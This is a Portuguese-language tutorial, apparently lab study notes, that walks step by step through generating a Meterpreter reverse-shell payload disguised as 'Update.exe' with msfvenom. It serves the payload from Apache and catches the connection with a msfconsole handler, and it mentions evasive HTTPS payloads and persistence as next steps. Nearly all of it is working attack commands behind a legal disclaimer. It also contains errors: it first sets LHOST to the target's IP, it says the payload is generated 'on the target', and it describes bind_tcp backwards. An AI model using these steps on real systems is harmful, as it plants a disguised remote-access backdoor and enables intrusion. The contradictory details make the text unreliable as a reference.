# 🐞 Adicionando Backdoor em um Executável

Documentação passo a passo para adicionar um backdoor (reverse shell via Meterpreter) em um executável — ambiente de **laboratório / estudos**.

> ⚠️ **Aviso legal:** usar backdoor em sistemas sem autorização é crime. Use apenas em máquinas suas ou em laboratórios isolados.

---

## Visão Geral

O objetivo é transformar um simples executável em uma porta de entrada para o Metasploit, permitindo ao atacante obter uma **shell reversa** (reverse shell) no alvo.

**Fluxo resumido:**

```
[Alvo] executa Update.exe ──> baixa/instala Meterpreter
                                      │
                                      ▼
                              reverse_tcp para o atacante
                                      │
                                      ▼
                            [Atacante] recebe shell reversa
```

---

## Pré-requisitos

| Item | Descrição |
|---|---|
| Metasploit Framework | `msfvenom` e `msfconsole` instalados |
| Apache2 | `service apache2 start` (servidor web para servir o payload) |
| IP do alvo | IP da máquina que vai executar o backdoor (ex: `192.168.1.100`) |
| IP do atacante | IP da máquina que vai escutar a conexão reversa (ex: `192.168.1.50`) |
| Porta | Porta escolhida para o listener (ex: `4444`) |
| Ambiente | Laboratório com VMs (ex: Kali atacando uma Windows/Linux) |

---

## Passo 1 — Gerar o payload com msfvenom

```bash
msfvenom -p windows/meterpreter/reverse_tcp -a x86 -platform windows -f exe LHOST=<IP_DO_ALVO> LPORT=4444 -o Update.exe
```

**O que cada parte faz:**

| Argumento | Significado |
|---|---|
| `-p windows/meterpreter/reverse_tcp` | Tipo do payload: Meterpreter com conexão **reversa** (o alvo inicia a conexão para o atacante) |
| `-a x86` | Arquitetura: executável de 32 bits |
| `-platform windows` | Plataforma: Windows |
| `-f exe` | Formato de saída: executável `.exe` |
| `LHOST=<IP_DO_ALVO>` | **IP do alvo** — quem vai abrir a conexão (no caso do reverse, é quem executa o malware) |
| `LPORT=4444` | Porta de destino da conexão |
| `-o Update.exe` | Nome do arquivo de saída |

> 💡 Na prática, o payload é montado com o IP do **atacante** (`LHOST=<IP_DO_ATACANTE>`) no `msfconsole`, pois é quem escuta.

---

## Passo 2 — Subir o servidor web

```bash
service apache2 start
```

---

## Passo 3 — Copiar o payload para o servidor web

```bash
cp Update.exe /var/www/html
cd /var/www/html && ls
```

O `ls` serve para confirmar que o arquivo foi copiado corretamente.

---

## Passo 4 — Iniciar o listener no atacante (msfconsole)

```bash
msfconsole
use multi/handler
set payload windows/meterpreter/reverse_tcp
info
set LHOST <IP_DO_ATACANTE>
set LPORT 4444
run
```

**Explicação:**

| Comando | Significado |
|---|---|
| `msfconsole` | Abre o console do Metasploit |
| `use multi/handler` | Carrega o módulo que escuta por conexões reversas |
| `set payload windows/meterpreter/reverse_tcp` | Define o payload a ser usado no handler |
| `info` | Mostra informações/dependências do payload (confirma se está OK) |
| `set LHOST <IP_DO_ATACANTE>` | IP **do atacante** que vai receber a conexão reversa |
| `set LPORT 4444` | Porta que o listener vai escutar |
| `run` | Inicia o listener (aguarda o alvo se conectar) |

---

## Fluxo completo (resumo rápido)

```bash
# 1. No ALVO (gerar payload com IP do ATACANTE)
msfvenom -p windows/meterpreter/reverse_tcp -a x86 -platform windows -f exe LHOST=<IP_ATACANTE> LPORT=4444 -o Update.exe

# 2. No SERVIDOR (subir Apache e copiar)
service apache2 start
cp Update.exe /var/www/html
cd /var/www/html && ls

# 3. No ATACANTE (iniciar listener)
msfconsole
use multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST <IP_ATACANTE>
set LPORT 4444
run
```

---

## Pontos importantes / próximos passos

- **Bind TCP:** trocar `reverse_tcp` por `bind_tcp` se precisar que o alvo inicie a conexão para dentro da rede (útil quando o alvo tem porta bloqueada para saída).
- **Payloads alternativos:** `windows/meterpreter/reverse_https` (mais evasivo), `linux/x86/shell_reverse_tcp`, etc.
- **Conexão HTTPS:** para tráfego cifrado, ajustar LHOST/LPORT e usar payloads como `reverse_https`.
- **Persistência:** um backdoor real geralmente inclui técnicas de persistência (agendador, serviço, inicialização).
- **Limpeza:** remover o arquivo copiado (`/var/www/html/Update.exe`) e parar o Apache após a simulação.

---

## Referência

- Documentação oficial do Metasploit: https://www.offensive-security.com/metasploit-framework-msfvenom/
